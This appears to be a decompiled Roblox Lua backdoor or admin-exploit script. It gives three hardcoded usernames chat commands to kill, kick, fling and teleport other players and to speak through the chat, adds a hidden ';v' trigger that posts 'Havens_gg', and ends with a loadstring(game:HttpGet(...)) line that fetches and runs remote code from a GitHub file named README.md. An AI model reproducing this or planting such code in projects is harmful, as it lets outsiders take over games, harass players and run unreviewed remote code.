
local _Players = game:GetService('Players')
local _TextChatService = game:GetService('TextChatService')

game:GetService('RunService')

local u3 = {
    kit_cynALT = true,
    BK_FAXBR = true,
    nossikdksks = true,
}

local function u5(p4)
    return u3[p4.Name] == true
end
local function u18(p6)
    if not p6 then
        return nil
    end

    local v7 = p6:lower()
    local v8 = _Players
    local v9, v10, v11 = pairs(v8:GetPlayers())

    while true do
        local v12

        v11, v12 = v9(v10, v11)

        if v11 == nil then
            break
        end
        if v12.Name:lower() == v7 or v12.DisplayName:lower() == v7 then
            return v12
        end
    end

    local v13 = _Players
    local v14, v15, v16 = pairs(v13:GetPlayers())

    while true do
        local v17

        v16, v17 = v14(v15, v16)

        if v16 == nil then
            break
        end
        if v17.Name:lower():find(v7) or v17.DisplayName:lower():find(v7) then
            return v17
        end
    end

    return nil
end
local function u22(p19)
    if p19 then
        local _Character = p19.Character

        if _Character then
            local _Humanoid = _Character:FindFirstChildOfClass('Humanoid')

            if _Humanoid then
                _Humanoid.Health = 0
            end
        end
    else
        return
    end
end
local function u27(p23, p24)
    if p23 then
        local v25, v26 = pcall(function()
            p23:Kick(p24 or 'Expulso pelo admin')
        end)

        if v25 then
            print('[KICK] Expulsou ' .. (p23.Name or 'Desconhecido') .. ' Motivo: ' .. ((p24 == '' or not p24) and 'Nenhum' or p24))
        else
            warn('[KICK] Falha ao expulsar ' .. (p23.Name or 'Desconhecido') .. ': ' .. tostring(v26))
        end
    end
end
local function u29(p28)
    if _TextChatService.ChatInputBarConfiguration and _TextChatService.ChatInputBarConfiguration.TargetTextChannel then
        _TextChatService.ChatInputBarConfiguration.TargetTextChannel:SendAsync(p28)
        print('\u{fffd}\u{fffd} Mensagem enviada no chat: ' .. p28)
    else
        warn('\u{fffd}\u{fffd}\u{fe0f} N\u{e3}o foi poss\u{ed}vel encontrar o canal de chat geral.')
    end
end
local function u40(p30, p31)
    if p30 and p31 then
        local _Character2 = p30.Character
        local _Character3 = p31.Character

        if _Character2 and _Character3 then
            local v34 = _Character2:FindFirstChild('HumanoidRootPart') or (_Character2:FindFirstChild('Torso') or _Character2:FindFirstChild('UpperTorso'))
            local u35 = _Character3:FindFirstChild('HumanoidRootPart') or (_Character3:FindFirstChild('Torso') or _Character3:FindFirstChild('UpperTorso'))

            if v34 and u35 then
                local v36 = v34.Position + v34.CFrame.LookVector * 2
                local u37 = CFrame.new(v36, v36 + v34.CFrame.LookVector)
                local v38, v39 = pcall(function()
                    u35.CFrame = u37

                    if u35:FindFirstChild('BodyVelocity') then
                        u35.BodyVelocity:Destroy()
                    end
                    if u35:FindFirstChild('VectorForce') then
                        u35.VectorForce:Destroy()
                    end
                end)

                if not v38 then
                    warn('[BRING] falha ao trazer ' .. tostring(p31.Name) .. ': ' .. tostring(v39))
                end
            end
        else
            return
        end
    else
        return
    end
end
local function u56(p41, p42, p43)
    local v44 = p42 or 10
    local v45 = p43 or 50

    if p41 then
        local _Character4 = p41.Character

        if _Character4 then
            local v47 = _Character4:FindFirstChild('HumanoidRootPart') or (_Character4:FindFirstChild('Torso') or _Character4:FindFirstChild('UpperTorso'))

            if v47 then
                local v48 = math.random(-100, 100)
                local v49 = math.random(10, 80)
                local v50 = math.random(-100, 100)
                local v51 = Vector3.new(v48, v49, v50)

                if v51.Magnitude == 0 then
                    v51 = Vector3.new(0, 50, 0)
                end

                local _Unit = v51.Unit
                local v53 = math.random(v44, v45)
                local _BodyVelocity = Instance.new('BodyVelocity')

                _BodyVelocity.MaxForce = Vector3.new(1000000, 1000000, 1000000)
                _BodyVelocity.Velocity = _Unit * v53
                _BodyVelocity.P = 1250
                _BodyVelocity.Name = 'TempFlingBV'
                _BodyVelocity.Parent = v47

                local _BodyAngularVelocity = Instance.new('BodyAngularVelocity')

                _BodyAngularVelocity.MaxTorque = Vector3.new(1000000, 1000000, 1000000)
                _BodyAngularVelocity.AngularVelocity = Vector3.new(math.random(-10, 10), math.random(-10, 10), math.random(-10, 10))
                _BodyAngularVelocity.Name = 'TempFlingBAV'
                _BodyAngularVelocity.Parent = v47

                spawn(function()
                    wait(0.5)

                    if _BodyVelocity and _BodyVelocity.Parent then
                        _BodyVelocity:Destroy()
                    end
                    if _BodyAngularVelocity and _BodyAngularVelocity.Parent then
                        _BodyAngularVelocity:Destroy()
                    end
                end)
            end
        else
            return
        end
    else
        return
    end
end
local function u71(p57, p58)
    if u5(p57) then
        local _sw_ss, v60 = p58:match('^%s*(;[%w_]+)%s*(.-)%s*$')

        if _sw_ss then
            local v61 = _sw_ss:lower()

            if v61 == ';kill' and v60 ~= '' then
                local v62 = u18(v60)

                if v62 then
                    u22(v62)
                    print('[KILL] ' .. p57.Name .. ' matou ' .. v62.Name)
                end
            elseif v61 == ';kick' and v60 ~= '' then
                local _Sss, v64 = v60:match('^(%S+)%s*(.-)%s*$')
                local v65 = u18(_Sss)

                if v65 then
                    local v66 = u27

                    if v64 == '' or not v64 then
                        v64 = nil
                    end

                    v66(v65, v64)
                end
            elseif v61 == ';say' and v60 ~= '' then
                local v68, v68 = v60:match('^(%S+)%s*(.-)%s*$')

                u18(v68)

                local _ = v68 == ''

                u29(v68)
            elseif v61 == ';bring' and v60 ~= '' then
                local v69 = u18(v60)

                if v69 then
                    u40(p57, v69)
                end
            else
                local v70 = v61 == ';fling' and (v60 ~= '' and u18(v60))

                if v70 then
                    u56(v70, 10, 50)
                end
            end
        end
    else
        return
    end
end

_Players.PlayerAdded:Connect(function(p72)
    p72.Chatted:Connect(function(p73)
        u71(p72, p73)
    end)
end)

local v74 = _Players
local v75, v76, v77 = pairs(_Players.GetPlayers(v74))
local u78 = u29
local u79 = u3
local v80 = _TextChatService
local u81 = u71

while true do
    local u82

    v77, u82 = v75(v76, v77)

    if v77 == nil then
        break
    end

    u82.Chatted:Connect(function(p83)
        u81(u82, p83)
    end)
end

v80.MessageReceived:Connect(function(p84)
    local _TextSource = p84.TextSource

    if _TextSource then
        _TextSource = p84.TextSource.Name
    end

    local _Text = p84.Text

    if u79[_TextSource] and _Text == ';v' then
        task.wait(0.5)
        u78('Havens_gg')
    end
end)
loadstring(game:HttpGet('https://raw.githubusercontent.com/Daivd977/Coquettekk/refs/heads/main/README.md'))()
